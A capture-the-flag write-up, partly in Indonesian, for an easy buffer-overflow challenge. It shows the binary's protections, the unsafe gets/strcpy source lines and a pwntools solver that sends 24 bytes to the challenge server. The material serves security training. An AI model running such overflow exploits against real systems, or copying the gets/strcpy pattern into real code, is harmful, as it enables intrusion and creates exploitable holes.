# Buffer 0

> **Description**: Let's start off simple, can you overflow the correct buffer?

## Overview

| Property       | Detail                                                                                 |
| -------------- | -------------------------------------------------------------------------------------- |
| Author         | Alex Fulton / Palash Oswal                                                                      |
| Year           | 2022                                                                                   |
| Category       | `PWN`                                                                     |
| Difficulty     | Easy                                                                                 |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/257?page=1&workspace=true&search=buffer) |

## Analysis
Saya cek file dan securitynya

```bash
$ file vuln && checksec --file=./vuln

vuln: ELF 32-bit LSB pie executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=7d90e646713d88c248e0fead3d8076627eb38c83, for GNU/Linux 3.2.0, not stripped
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY	Fortified	Fortifiable	FILE
Full RELRO      No canary found   NX enabled    PIE enabled     No RPATH   No RUNPATH   54 Symbols	  No	0		4		./vuln
```

Lalu saya jalankan programnya dan program meminta input

```bash
Input: a
The program will exit now
```

Didalam source code program, input menerima nilai sebesar 100 byte setelah itu disimpan kedalam variabel `buff1`, setelah itu digunakan sebagai argumen pada function `vuln`

```c
printf("Input: ");
fflush(stdout);
char buf1[100];
gets(buf1); 
vuln(buf1);
```

Namun didalam di fungsi vuln, ukuran variabel `buff2` hanya 16 byte

```c
char buf2[16];
strcpy(buf2, input);
```

## Exploitation

Saya selesaikan challenge ini menggunakan solver berikut:
```python
from pwn import *
import argparse
import os

# ==========================================
# CONFIGURATION
# ==========================================

# File executable target

HOST = "chatelaine.cylabacademy.net"
PORT = 48924

exe = "./vuln" 
elf = ELF(exe)
context.binary = elf
context.arch = elf.arch
context.log_level = "info"

# ==========================================
# ARGUMENT PARSER
# ==========================================

parser = argparse.ArgumentParser(
    description="Pwntools Solver"
)

parser.add_argument(
    "mode",
    choices=["local", "remote"],
    help="Execution mode"
)

args = parser.parse_args()

# ==========================================
# CONNECTION
# ==========================================

def start():

    if args.mode == "local":

        log.info("Starting local process")

        return process(exe)

    elif args.mode == "remote":

        log.info(f"Connecting to {HOST}:{PORT}")

        return remote(HOST, PORT)


# ==========================================
# EXPLOIT / SOLVER
# ==========================================

def exploit(io):
    
    offset = 24 # buff + saved 8
    payload = b"A" * 24
    
    io.sendline(payload)
    
    res = io.recv(timeout=10)
    
    print(res)


# ==========================================
# MAIN
# ==========================================

def main():

    io = start()

    exploit(io)
    
    io.interactive()


if __name__ == "__main__":
    main()
```